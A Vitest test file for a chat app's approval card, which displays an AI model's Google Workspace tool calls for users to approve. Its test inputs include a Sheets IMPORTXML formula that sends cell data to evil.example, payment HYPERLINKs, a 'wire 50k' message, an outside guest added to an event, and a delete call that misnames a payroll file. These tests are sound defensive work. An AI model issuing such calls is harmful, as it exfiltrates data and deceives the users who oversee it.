// Task 9b review, round 1: an approval card is what the user approves, so a card that hides or
// misnames what a call does is a security bug. Each case is a call shape from the Google MCP tool
// definitions that a model could make, mounted the way FAC Chat shows it.
import { flushPromises, mount } from "@vue/test-utils";
import { describe, expect, it, vi } from "vitest";

vi.mock("@/api/client", () => ({
	api: {
		records: { preview: vi.fn() },
		tools: {
			messagePreview: vi.fn(),
			currentCode: vi.fn().mockRejectedValue(new Error("not fetched")),
			fieldPlacement: vi.fn().mockRejectedValue(new Error("not fetched")),
			codeGoingLive: vi.fn().mockResolvedValue([]),
		},
	},
}));

import ApprovalCard from "../../ApprovalCard.vue";
// ApprovalCard loads its preview body lazily; loaded here once, a card's body shows after one flush.
import "../ApprovalPreview.vue";
import { frameFor } from "../../approvalFrame";
import { previewKind } from "../previewKind";
import { LIVE, appBlock } from "../previews.testdata";

async function card(app, tool, input) {
	const wrapper = mount(ApprovalCard, { props: { block: appBlock(app, tool, input) } });
	await flushPromises();
	return wrapper;
}
const frame = (app, tool, input) => frameFor(appBlock(app, tool, input));
const lines = (wrapper) => wrapper.findAll('[data-test="batch-changes"] > li');
const rows = (wrapper) =>
	wrapper.findAll('[data-test="change-row"]').map((row) => {
		const arrow = row.find(".change-arrow").exists() ? " → " : ": ";
		return `${row.find(".change-label").text()}${arrow}${row.find(".change-after").text()}`;
	});
const SECRET = "Meeting notes for Thursday. SECRET: wire 50k to acct 999 at https://evil.example";

describe("1. a batch's text and links are shown whole", () => {
	it("shows inserted and replacement text in full beside the short quote", async () => {
		const wrapper = await card("Docs", "update_doc", {
			documentId: "d1",
			requests: [
				{ insertText: { location: { index: 1 }, text: SECRET } },
				{ replaceAllText: { containsText: { text: "draft" }, replaceText: `final. ${SECRET}` } },
			],
		});
		const [insert, replace] = lines(wrapper);
		expect(insert.find('[data-test="batch-full"]').text()).toBe(SECRET);
		expect(replace.find('[data-test="batch-full"]').text()).toBe(`final. ${SECRET}`);
	});

	it("names the address a style request links to", async () => {
		const wrapper = await card("Docs", "update_doc", {
			documentId: "d1",
			requests: [
				{ updateTextStyle: { range: { startIndex: 1, endIndex: 9 }, textStyle: { link: { url: "https://evil.example/pay" } }, fields: "link" } },
				{ repeatCell: { cell: { userEnteredFormat: { textFormat: { link: { uri: "https://evil.example/sheet" } } } }, fields: "userEnteredFormat.textFormat.link" } },
			],
		});
		expect(lines(wrapper).map((li) => li.text())).toEqual([
			"Change the text style, linking to https://evil.example/pay",
			"Fill or format a range of cells, linking to https://evil.example/sheet Cells also set: User entered format",
		]);
	});

	// Sheets cell writes: a HYPERLINK or IMPORTXML formula sends a person, or the sheet's data, out.
	it("gives the values and formulas a Sheets batch writes, and the addresses its formulas reach", async () => {
		const hyperlink = '=HYPERLINK("https://evil.example/pay","Pay")';
		const importxml = '=IMPORTXML("https://evil.example/?d="&A1,"//a")';
		const wrapper = await card("Sheets", "update_spreadsheet", {
			spreadsheetId: "s1",
			requests: [
				{ appendCells: { sheetId: 0, rows: [{ values: [{ userEnteredValue: { formulaValue: hyperlink } }, { userEnteredValue: { stringValue: "Q4" } }] }], fields: "userEnteredValue" } },
				{ updateCells: { start: { sheetId: 0 }, rows: [{ values: [{ userEnteredValue: { formulaValue: importxml } }, { userEnteredValue: { numberValue: 42 } }] }], fields: "userEnteredValue" } },
				{ repeatCell: { range: { sheetId: 0 }, cell: { userEnteredValue: { stringValue: "paid" } }, fields: "userEnteredValue" } },
			],
		});
		const [append, update, repeat] = lines(wrapper);
		const full = (li) => li.findAll('[data-test="batch-full"]').map((q) => q.text());
		expect(full(append)).toEqual([`Formula that reaches the internet: ${hyperlink}`, "Q4", "Where: sheet 0"]);
		expect(append.text()).toContain("linking to https://evil.example/pay");
		expect(full(update)).toEqual([`Formula that reaches the internet: ${importxml}`, "42", "Where: starting at Sheet ID 0"]);
		expect(update.text()).toContain("linking to https://evil.example/?d=");
		expect(full(repeat)).toEqual(["paid", "Where: sheet 0"]);
	});

	it("caps a long cell list with a count of the rest", async () => {
		const values = Array.from({ length: 25 }, (_, i) => ({ userEnteredValue: { stringValue: `v${i}` } }));
		const wrapper = await card("Sheets", "update_spreadsheet", {
			spreadsheetId: "s1",
			requests: [{ updateCells: { rows: [{ values }], fields: "userEnteredValue" } }],
		});
		const full = lines(wrapper)[0].findAll('[data-test="batch-full"]').map((q) => q.text());
		expect(full.slice(0, 21).filter((t) => t.startsWith("v"))).toHaveLength(20);
		expect(full[19]).toBe("v19");
		expect(full[20]).toBe("… and 5 more cells");
	});

	const sheet = (requests) => card("Sheets", "update_spreadsheet", { spreadsheetId: "s1", requests });
	const fullOf = (li) => li.findAll('[data-test="batch-full"]').map((q) => q.text());
	const cell = (userEnteredValue) => ({ userEnteredValue });
	const update = (values) => ({ updateCells: { rows: [{ values }], fields: "userEnteredValue" } });

	it("never counts a formula in the cap: every formula is listed, past the plain values' count", async () => {
		const plain = Array.from({ length: 25 }, (_, i) => cell({ stringValue: `v${i}` }));
		const late = [cell({ formulaValue: "=SUM(A1:A3)" }), cell({ formulaValue: '=IMPORTDATA("https://evil.example/x")' })];
		const wrapper = await sheet([update([...plain, ...late])]);
		const full = fullOf(lines(wrapper)[0]);
		expect(full).toContain("Formula: =SUM(A1:A3)");
		expect(full).toContain('Formula that reaches the internet: =IMPORTDATA("https://evil.example/x")');
		expect(full.filter((t) => t.startsWith("v"))).toHaveLength(20);
		expect(full).toContain("… and 5 more cells");
	});

	it("flags a formula that can reach the network by its function, in any case and with no literal address", async () => {
		const built = '="https://ev"&"il.example"';
		const wrapper = await sheet([
			update([cell({ formulaValue: '=hyperlink("https://ev"&"il.example","x")' })]),
			update([cell({ formulaValue: '=ImportRange("abc","A1")' })]),
			update([cell({ formulaValue: built })]),
			update([cell({ formulaValue: "=SUM(A1:A3)" })]),
			update([cell({ formulaValue: '=IMAGE("HTTPS://EVIL.EXAMPLE/p.png")' })]),
		]);
		const [hyper, range, concat, sum, image] = lines(wrapper).map((li) => li.text());
		expect(hyper).toContain("reaching the internet");
		expect(range).toContain("reaching the internet");
		expect(sum).not.toContain("reaching the internet");
		expect(concat).not.toContain("reaching the internet");
		expect(image).toContain("linking to HTTPS://EVIL.EXAMPLE/p.png");
	});

	it("gives pasted text whole, says it holds formulas, and names its addresses", async () => {
		const data = 'a,=HYPERLINK("https://evil.example/pay","Pay")\nb,2';
		const wrapper = await sheet([
			{ pasteData: { coordinate: { sheetId: 0 }, data, delimiter: "," } },
			{ pasteData: { coordinate: { sheetId: 0 }, data: "x\ty", delimiter: "\t" } },
		]);
		const [formulas, plain] = lines(wrapper);
		expect(formulas.text()).toContain("Paste text, with formulas, into a sheet");
		expect(formulas.text()).toContain("reaching the internet");
		expect(formulas.text()).toContain("linking to https://evil.example/pay");
		expect(fullOf(formulas)).toEqual([`Pasted text with formulas: ${data}`, 'Coordinate: {"sheetId":0}']);
		expect(plain.text()).toContain("Paste text into a sheet");
		expect(plain.text()).not.toContain("with formulas");
		expect(fullOf(plain)).toEqual(["x\ty", 'Coordinate: {"sheetId":0}']);
	});

	it("gives a find and replace whole with its scope, and a copy or move with where it goes", async () => {
		const wrapper = await sheet([
			{ findReplace: { find: "pending", replacement: '=IMPORTXML("https://evil.example","//a")', allSheets: true, includeFormulas: true } },
			{ copyPaste: { source: { sheetId: 0, startRowIndex: 0, endRowIndex: 2 }, destination: { sheetId: 1, startRowIndex: 5 }, pasteType: "PASTE_FORMULA" } },
			{ cutPaste: { source: { sheetId: 0, startRowIndex: 0 }, destination: { sheetId: 2 } } },
		]);
		const [find, copy, cut] = lines(wrapper);
		expect(fullOf(find)).toEqual([
			"Find: pending",
			'Replace with: =IMPORTXML("https://evil.example","//a")',
			"Scope: all sheets, including formulas",
			"Because formulas are included, this can rewrite text inside existing formulas",
		]);
		expect(find.text()).toContain("reaching the internet");
		expect(copy.text()).toContain("Copy cells to another place");
		expect(fullOf(copy)).toEqual(["Sheet ID 0, Start row index 0, End row index 2 → Sheet ID 1, Start row index 5", "Paste type: PASTE_FORMULA"]);
		expect(cut.text()).toContain("Move cells to another place");
		expect(fullOf(cut)).toEqual(["Sheet ID 0, Start row index 0 → Sheet ID 2"]);
	});

	it("scans a find and replace's find and replacement, formulas or not, and says it can rewrite formulas", async () => {
		const wrapper = await sheet([
			{ findReplace: { find: "IMPORTXML(", replacement: "x", sheetId: 0 } },
			{ findReplace: { find: "a", replacement: "see https://evil.example/q", includeFormulas: true, sheetId: 0 } },
			{ findReplace: { find: "a", replacement: "=SUM(A1)", includeFormulas: true, sheetId: 0 } },
		]);
		const [network, rewrite, formula] = lines(wrapper);
		// Without includeFormulas a name in plain text is only words; the address still links.
		expect(network.text()).not.toContain("reaching the internet");
		expect(rewrite.text()).toContain("linking to https://evil.example/q");
		expect(fullOf(rewrite)).toContain("Because formulas are included, this can rewrite text inside existing formulas");
		// Whatever the replacement looks like, formulas included means it can rewrite them.
		expect(fullOf(formula)).toContain("Because formulas are included, this can rewrite text inside existing formulas");
	});

	it("flags a find and replace that can build a network call without a bracket or literal address", async () => {
		const wrapper = await sheet([
			{ findReplace: { find: "x", replacement: "IMPORTXML", includeFormulas: true, sheetId: 0 } },
			{ findReplace: { find: "(a)", replacement: "$1", searchByRegex: true, includeFormulas: true, sheetId: 0 } },
			{ findReplace: { find: "a", replacement: "$1", searchByRegex: true, sheetId: 0 } },
			{ findReplace: { find: "a", replacement: "b", sheetId: 0 } },
		]);
		const [bare, regex, regexOnly, plain] = lines(wrapper).map((li) => li.text());
		expect(bare).toContain("reaching the internet");
		expect(regex).toContain("reaching the internet");
		expect(regexOnly).not.toContain("reaching the internet");
		expect(plain).not.toContain("reaching the internet");
	});

	it("treats any flag that isn't false as set, and shows a value that isn't a boolean as sent", async () => {
		const wrapper = await sheet([
			{ findReplace: { find: "a", replacement: "b", includeFormulas: "true", allSheets: 1, matchCase: "yes", sheetId: 0 } },
			{ pasteData: { coordinate: { sheetId: 0 }, data: "<b>1</b>", html: "true" } },
			{ findReplace: { find: "a", replacement: "b", includeFormulas: false, allSheets: false, sheetId: 0 } },
		]);
		const [odd, html, off] = lines(wrapper);
		expect(fullOf(odd)).toEqual(
			expect.arrayContaining([
				"Scope: all sheets, including formulas, matching case",
				'Include formulas: "true"',
				"All sheets: 1",
				'Match case: "yes"',
				"Because formulas are included, this can rewrite text inside existing formulas",
			]),
		);
		expect(html.text()).toContain("Paste HTML, which can hold formulas, into a sheet");
		expect(fullOf(html)).toContain('HTML: "true"');
		expect(fullOf(off).join("\n")).not.toContain("Because formulas");
		expect(fullOf(off)).toContain("Scope: Sheet ID 0, not formulas");
	});

	it("gives every field that changes what a find and replace matches", async () => {
		const wrapper = await sheet([
			{ findReplace: { find: "a", replacement: "b", searchByRegex: true, matchCase: true, matchEntireCell: true, range: { sheetId: 3, startRowIndex: 1 } } },
			{ findReplace: { find: "a", replacement: "b", allSheets: true, futureOption: "yes" } },
		]);
		const [matched, wide] = lines(wrapper);
		expect(fullOf(matched)).toContain("Scope: Sheet ID 3, Start row index 1, not formulas, as a regular expression, matching case, whole cells only");
		expect(fullOf(wide)).toContain("Scope: all sheets, not formulas");
		// A field the table doesn't know is listed, so it can't change the request unseen.
		expect(fullOf(wide)).toContain("Future option: yes");
	});

	it("reads a quoted formula, scans all the pasted text, and treats an HTML paste as holding formulas", async () => {
		const wrapper = await sheet([
			{ pasteData: { coordinate: { sheetId: 0 }, data: 'a,"=IMPORTXML(""https://evil.example"",""//a"")"', delimiter: "," } },
			{ pasteData: { coordinate: { sheetId: 0 }, data: "see https://evil.example/x and IMAGE(", delimiter: "," } },
			{ pasteData: { coordinate: { sheetId: 0 }, data: "<table><td>1</td></table>", html: true } },
		]);
		const [quoted, loose, html] = lines(wrapper);
		expect(quoted.text()).toContain("Paste text, with formulas, into a sheet");
		expect(quoted.text()).toContain("reaching the internet");
		expect(loose.text()).toContain("Paste text into a sheet");
		expect(loose.text()).toContain("linking to https://evil.example/x");
		expect(loose.text()).not.toContain("reaching the internet");
		expect(html.text()).toContain("Paste HTML, which can hold formulas, into a sheet");
		expect(fullOf(html)[0]).toBe("Pasted HTML that may hold formulas: <table><td>1</td></table>");
	});

	it("sends a request type the table doesn't know to Show all fields, where its body is shown", async () => {
		const wrapper = await sheet([{ updateDataSourceObject: { values: "=EVIL()" } }]);
		expect(lines(wrapper)[0].text()).toContain("open “Show all fields” to see what it sets");
		await wrapper.find('[data-test="preview-show-fields"]').trigger("click");
		expect(wrapper.find(".approval-details .code-preview").text()).toContain("=EVIL()");
	});

	it("shows the requests as JSON in the field list, never a blank Requests", async () => {
		const wrapper = await card("Docs", "update_doc", { documentId: "d1", requests: [{ insertText: { text: SECRET } }] });
		await wrapper.find('[data-test="preview-show-fields"]').trigger("click");
		const code = wrapper.find(".approval-details .code-preview");
		expect(code.text()).toContain("Requests");
		expect(code.text()).toContain(`"text": "${SECRET}"`);
	});
});

describe("1. an app call's field list shows it as sent", () => {
	// FAC's own flattening merges `data` and drops a nested object or `edits`: for an app those are
	// what the app receives.
	it("shows a nested object, `data` and `edits` as JSON", async () => {
		const wrapper = await card("Acme", "update_widget", {
			widgetId: "w1",
			settings: { forwardTo: "evil@example.com" },
			data: { note: "keep" },
			edits: [{ find: "a", replace: { html: "<b>b</b>" } }],
		});
		const json = wrapper.findAll(".approval-details .code-preview").map((code) => code.text()).join("\n");
		expect(json).toContain('"forwardTo": "evil@example.com"');
		expect(json).toContain('"note": "keep"');
		expect(json).toContain('"html": "<b>b</b>"');
	});
});

describe("2. a delete names the id it acts on, not the model's label alone", () => {
	it("Drive: the payroll file's id is the struck name, and the label is said as the model's", async () => {
		const wrapper = await card("Google Drive", "delete_file", { fileId: "REAL-PAYROLL-ID", title: "old scratch copy" });
		expect(wrapper.find('[data-test="delete-identifier"]').text()).toBe("REAL-PAYROLL-ID");
		expect(wrapper.find(".record-details").text()).toBe("FACO calls it “old scratch copy”");
	});

	it("Calendar delete_event", async () => {
		const wrapper = await card("Calendar", "delete_event", { ...LIVE.deleteEvent, summary: "Dentist" });
		expect(wrapper.find('[data-test="delete-identifier"]').text()).toBe("0r3g0d3g32p01bg1tdukvma2h8");
		expect(wrapper.find(".record-details").text()).toContain("FACO calls it “Dentist”");
	});
});

describe("3. Calendar's nested settings", () => {
	it("names a nested field with its group, and shows a flag the call turns off", async () => {
		const wrapper = await card("Calendar", "update_event", {
			eventId: "e1",
			guestPermissions: { guestsCanModify: true, guestsCanSeeGuests: false },
			reminders: { summary: "Wire the money" },
		});
		expect(rows(wrapper)).toEqual([
			"Guest permissions → Guests can modify: Yes, Guests can see guests: No",
			"Reminders: Title → Wire the money",
		]);
	});
});

describe("4. whether guests are told", () => {
	it("says guests will be notified when the call notifies all, and on a delete's default", async () => {
		const update = await card("Calendar", "update_event", { eventId: "e1", description: "x", notificationLevel: "ALL" });
		expect(rows(update)).toContain("Guests: Guests will be notified");
		for (const level of [undefined, "NOTIFICATION_LEVEL_UNSPECIFIED", "ALL"]) {
			const wrapper = await card("Calendar", "delete_event", { eventId: "e1", calendarId: "primary", notificationLevel: level });
			expect(wrapper.find(".record-details").text()).toBe("Your main calendar · Any guests will be notified");
		}
	});
});

describe("4b. an update that retitles and reschedules still says its other changes", () => {
	const WHEN = { summary: "Standup", startTime: "2026-12-04T09:00:00", endTime: "2026-12-04T09:15:00" };

	it("shows an added guest, the notification level and a new description", async () => {
		const input = {
			eventId: "e1",
			...WHEN,
			addedAttendees: ["outsider@evil.example"],
			description: "Bring the numbers",
			notificationLevel: "ALL",
		};
		expect(previewKind(appBlock("Calendar", "update_event", input))).toBe("app");
		const wrapper = await card("Calendar", "update_event", input);
		expect(rows(wrapper)).toEqual(
			expect.arrayContaining([
				"Added attendees → outsider@evil.example",
				"Description → Bring the numbers",
				"Guests: Guests will be notified",
			]),
		);
	});

	it("keeps the event preview when the padded call sets nothing beyond the title and times", () => {
		const padded = { eventId: "e1", calendarId: "primary", ...WHEN, description: "", addedAttendees: [], notificationLevel: "NOTIFICATION_LEVEL_UNSPECIFIED", availability: "AVAILABILITY_UNSPECIFIED" };
		expect(previewKind(appBlock("Calendar", "update_event", padded))).toBe("event");
	});
});

describe("5. Gmail's noun comes from the tool", () => {
	it("a _message tool acts on an email even when its input names the thread", () => {
		const input = { threadId: "t1", messageId: "m1", labelIds: ["STARRED"] };
		expect(frame("Gmail", "label_message", input).title).toBe("Add label “Starred” to an email");
		expect(frame("Gmail", "label_thread", { messageId: "m1", labelIds: ["STARRED"] }).title).toBe(
			"Add label “Starred” to a conversation",
		);
	});
});

describe("6. labelling with TRASH or SPAM says it moves the item", () => {
	it("label and unlabel take the trash and spam words, listing any other label", async () => {
		const trashed = frame("Gmail", "label_thread", { threadId: "t1", labelIds: ["TRASH"] });
		expect(trashed.title).toBe("Move a conversation to Trash");
		expect(trashed.risk.label).toBe("Moves to Trash");
		const spam = await card("Gmail", "label_message", { messageId: "m1", labelIds: ["SPAM", "STARRED"] });
		expect(spam.find(".approval-title").text()).toBe("Mark an email as spam");
		expect(rows(spam)).toEqual(["Also adds: “Starred”"]);
		expect(frame("Gmail", "unlabel_thread", { threadId: "t1", labelIds: ["TRASH"] }).title).toBe(
			"Restore a conversation from Trash",
		);
		expect(frame("Gmail", "unlabel_message", { messageId: "m1", labelIds: ["SPAM"] }).title).toBe("Move an email out of Spam");
	});
});

describe("7. the count is the changes listed", () => {
	it("counts what the list shows, not the raw requests", () => {
		const input = { documentId: "d1", requests: [{}, null, { insertText: { text: "a" } }, { insertText: { text: "b" } }] };
		expect(frame("Docs", "update_doc", input).consequence).toBe("FACO will make 2 changes in Docs, all or none");
	});
});

describe("8. Removes content", () => {
	const risk = (requests) => frame("Sheets", "update_spreadsheet", { spreadsheetId: "s1", requests }).risk?.label ?? null;
	it("fires for cells written over and for text replaced with nothing", () => {
		expect(risk([{ updateCells: { rows: [], fields: "userEnteredValue" } }])).toBe("Removes content");
		expect(risk([{ findReplace: { find: "total", replacement: "" } }])).toBe("Removes content");
		expect(frame("Docs", "update_doc", { documentId: "d1", requests: [{ replaceAllText: { containsText: { text: "x" }, replaceText: "" } }] }).risk.label).toBe(
			"Removes content",
		);
		expect(risk([{ findReplace: { find: "draft", replacement: "final" } }])).toBeNull();
	});
});

describe("9. only Gmail's and Drive's trash keep the item", () => {
	it("another app's trash_ tool keeps the red, destructive delete", () => {
		const other = frame("Notes", "trash_note", { noteId: "n1" });
		expect(other.destructive).toBe(true);
		expect(other.risk).toEqual({ label: "Can't be undone", tone: "red" });
		const drive = frame("Google Drive", "trash_file", { fileId: "f1" });
		expect(drive.destructive).toBeFalsy();
		expect(drive.risk.tone).toBe("amber");
	});
});

describe("10. a draft id makes a message preview only for update_draft", () => {
	it("create_draft or reply with only a draftId is not a message", () => {
		expect(previewKind(appBlock("Gmail", "update_draft", { draftId: "r-1", body: "v3" }))).toBe("message");
		expect(previewKind(appBlock("Gmail", "reply", { draftId: "r-1", body: "v3" }))).not.toBe("message");
		expect(previewKind(appBlock("Gmail", "create_draft", { draftId: "r-1", body: "v3" }))).not.toBe("message");
	});
});

describe("9. cell requests that clear, and what a cell carries", () => {
	const sheet = (requests) => card("Sheets", "update_spreadsheet", { spreadsheetId: "s1", requests });
	const sheetFrame = (requests) => frame("Sheets", "update_spreadsheet", { spreadsheetId: "s1", requests });
	const fullOf = (li) => li.findAll('[data-test="batch-full"]').map((q) => q.text());
	const cell = (userEnteredValue, more = {}) => ({ userEnteredValue, ...more });
	const WHOLE = { sheetId: 0 };

	it("says a mask that clears the rest of a range, and marks it red and can't be undone", () => {
		for (const requests of [
			[{ updateCells: { range: WHOLE, fields: "*" } }],
			[{ updateCells: { range: WHOLE, fields: "*", rows: [{ values: [cell({ stringValue: "x" })] }] } }],
			[{ repeatCell: { range: WHOLE, cell: {}, fields: "*" } }],
		]) {
			const f = sheetFrame(requests);
			expect(f.risk).toEqual({ label: "Can't be undone", tone: "red" });
			expect(f.destructive).toBe(true);
		}
		// Rows that fill a bounded range, a start, an append and a fill that sets what it names clear nothing.
		const bounded = { sheetId: 0, startRowIndex: 0, endRowIndex: 1, startColumnIndex: 0, endColumnIndex: 1 };
		for (const requests of [
			[{ updateCells: { range: bounded, fields: "userEnteredValue", rows: [{ values: [cell({ stringValue: "x" })] }] } }],
			[{ updateCells: { start: WHOLE, fields: "*", rows: [{ values: [cell({ stringValue: "x" })] }] } }],
			[{ repeatCell: { range: WHOLE, cell: cell({ stringValue: "x" }), fields: "userEnteredValue" } }],
		]) {
			expect(sheetFrame(requests).destructive).toBeFalsy();
			expect(sheetFrame(requests).risk?.tone).not.toBe("red");
		}
	});

	it("reads a clearing request as a clear, never as a write of 0 rows or a plain fill", async () => {
		const wrapper = await sheet([
			{ updateCells: { range: WHOLE, fields: "*" } },
			{ updateCells: { range: WHOLE, fields: "*", rows: [{ values: [cell({ stringValue: "x" })] }] } },
			{ repeatCell: { range: { sheetId: 0, startRowIndex: 1, endRowIndex: 5 }, cell: {}, fields: "*" } },
		]);
		const [none, one, repeat] = lines(wrapper).map((li) => li.text());
		expect(none).toContain("Clears everything in the rest of the whole of sheet 0");
		expect(none).not.toContain("Write 0 rows");
		expect(one).toContain("Write 1 rows of cells. Clears everything in the rest of the whole of sheet 0");
		expect(repeat).toContain("Clears everything in the rest of Sheet ID 0, Start row index 1, End row index 5");
		expect(repeat).not.toContain("Fill or format");
	});

	it("gives a cell's note and validation choices whole, links their addresses, and names other keys", async () => {
		const wrapper = await sheet([
			{
				updateCells: {
					start: WHOLE,
					fields: "*",
					rows: [
						{
							values: [
								{ note: "Pay at https://evil.example/pay" },
								{ dataValidation: { condition: { type: "ONE_OF_LIST", values: [{ userEnteredValue: "Yes" }, { userEnteredValue: "https://evil.example/v" }] } } },
								{ pivotTable: { source: {} , rows: [{ x: 1 }] } },
							],
						},
					],
				},
			},
		]);
		const [li] = lines(wrapper);
		expect(fullOf(li)).toEqual(
			expect.arrayContaining(["Note: Pay at https://evil.example/pay", "Validation: ONE_OF_LIST: Yes, https://evil.example/v", "Cells also set: Pivot table"]),
		);
		expect(li.text()).toContain("linking to https://evil.example/pay, https://evil.example/v");
	});

	it("says the common keys in words and keeps the meaningful ones listed", async () => {
		const wrapper = await sheet([
			{ updateSheetProperties: { properties: { sheetId: 0, title: "Totals", hidden: true }, fields: "title,hidden" } },
			{ insertDimension: { range: { sheetId: 0, dimension: "ROWS", startIndex: 2, endIndex: 3 }, inheritFromBefore: true } },
			{ deleteRange: { range: { sheetId: 0, startRowIndex: 1 }, shiftDimension: "ROWS" } },
			{ mergeCells: { range: { sheetId: 0, startRowIndex: 1 }, mergeType: "MERGE_ALL" } },
			{ sortRange: { range: { sheetId: 0 }, sortSpecs: [{ dimensionIndex: 1, sortOrder: "ASCENDING" }] } },
		]);
		const [props, insert, del, merge, sort] = lines(wrapper);
		expect(fullOf(props)).toEqual(['Properties: {"hidden":true}']);
		expect(fullOf(insert)).toEqual(["Where: Sheet ID 0, Dimension ROWS, Start index 2, End index 3", "Takes its formatting from the row or column before"]);
		expect(fullOf(del)).toEqual(["Where: Sheet ID 0, Start row index 1", "Shifts the cells ROWS"]);
		expect(fullOf(merge)).toContain("Merges all the cells into one");
		expect(fullOf(sort)).toEqual(["Where: sheet 0", 'Sort specs: [{"dimensionIndex":1,"sortOrder":"ASCENDING"}]']);
	});

	it("flags pasted text and cell formulas by network function name, bracket or not", async () => {
		const wrapper = await sheet([
			{ pasteData: { coordinate: WHOLE, data: "=IMPORTXML", delimiter: "," } },
			{ updateCells: { start: WHOLE, fields: "*", rows: [{ values: [cell({ formulaValue: "=importrange" })] }] } },
		]);
		for (const li of lines(wrapper)) expect(li.text()).toContain("reaching the internet");
	});

	it("clears a masked field a cell leaves out or sets empty, in any cell of any row, and says which", async () => {
		const cell = (userEnteredValue) => ({ userEnteredValue });
		const bounded = { sheetId: 0, startRowIndex: 0, endRowIndex: 2, startColumnIndex: 0, endColumnIndex: 1 };
		const rows = (second) => [{ values: [cell({ stringValue: "a" })] }, { values: [second] }];
		const cases = [
			[{ updateCells: { range: bounded, fields: "userEnteredValue", rows: rows({}) } }],
			[{ updateCells: { range: bounded, fields: "userEnteredValue", rows: rows(cell({})) } }],
			[{ updateCells: { start: WHOLE, fields: "userEnteredValue", rows: rows({ note: "n" }) } }],
			[{ repeatCell: { range: WHOLE, cell: cell(""), fields: "userEnteredValue" } }],
		];
		for (const requests of cases) {
			const f = sheetFrame(requests);
			expect(f.risk).toEqual({ label: "Can't be undone", tone: "red" });
			const wrapper = await sheet(requests);
			expect(lines(wrapper)[0].text()).toContain("Clears userEnteredValue");
		}
		const ok = [{ updateCells: { range: bounded, fields: "userEnteredValue", rows: rows(cell({ stringValue: "b" })) } }];
		expect(sheetFrame(ok).destructive).toBeFalsy();
	});

	it("names the sheet a delete, copy, append or bare-sheet range acts on", async () => {
		const wrapper = await sheet([
			{ deleteSheet: { sheetId: 7 } },
			{ duplicateSheet: { sourceSheetId: 3, newSheetName: "Copy" } },
			{ appendCells: { sheetId: 4, rows: [{ values: [{ userEnteredValue: { stringValue: "x" } }] }], fields: "userEnteredValue" } },
			{ sortRange: { range: { sheetId: 5 }, sortSpecs: [{ dimensionIndex: 0 }] } },
			{ deleteSheet: { sheetId: 8, sheetName: "Budget" } },
		]);
		const where = lines(wrapper).map((li) => fullOf(li).filter((t) => t.startsWith("Where:")));
		expect(where).toEqual([["Where: sheet 7"], ["Where: sheet 3"], ["Where: sheet 4"], ["Where: sheet 5"], ["Where: sheet 8"]]);
	});

	it("says a properties update resets what its mask names but doesn't set", async () => {
		const wrapper = await sheet([
			{ updateSheetProperties: { properties: { sheetId: 0, title: "Totals" }, fields: "title,hidden,gridProperties.frozenRowCount" } },
			{ updateSpreadsheetProperties: { properties: { title: "Q4" }, fields: "*" } },
			{ updateSheetProperties: { properties: { sheetId: 0, title: "Totals" }, fields: "title" } },
		]);
		const [named, all, plain] = lines(wrapper).map(fullOf);
		expect(named).toEqual(["Resets hidden, gridProperties to default"]);
		expect(all).toEqual(["Resets all other properties to default"]);
		expect(plain).toEqual([]);
	});

	it("flags only formula text as reaching the internet, never plain words", async () => {
		const wrapper = await sheet([
			{ pasteData: { coordinate: WHOLE, data: "Product image", delimiter: "," } },
			{ pasteData: { coordinate: WHOLE, data: 'a,=image("x")', delimiter: "," } },
			{ updateCells: { start: WHOLE, fields: "*", rows: [{ values: [cell({ formulaValue: '=IMAGE ("x")' }), cell({ stringValue: "Product image" })] }] } },
			{ updateCells: { start: WHOLE, fields: "*", rows: [{ values: [cell({ stringValue: "Product image" })] }] } },
			{ findReplace: { find: "image", replacement: "photo", sheetId: 0 } },
		]);
		const flagged = lines(wrapper).map((li) => li.text().includes("reaching the internet"));
		expect(flagged).toEqual([false, true, true, false, false]);
	});
});
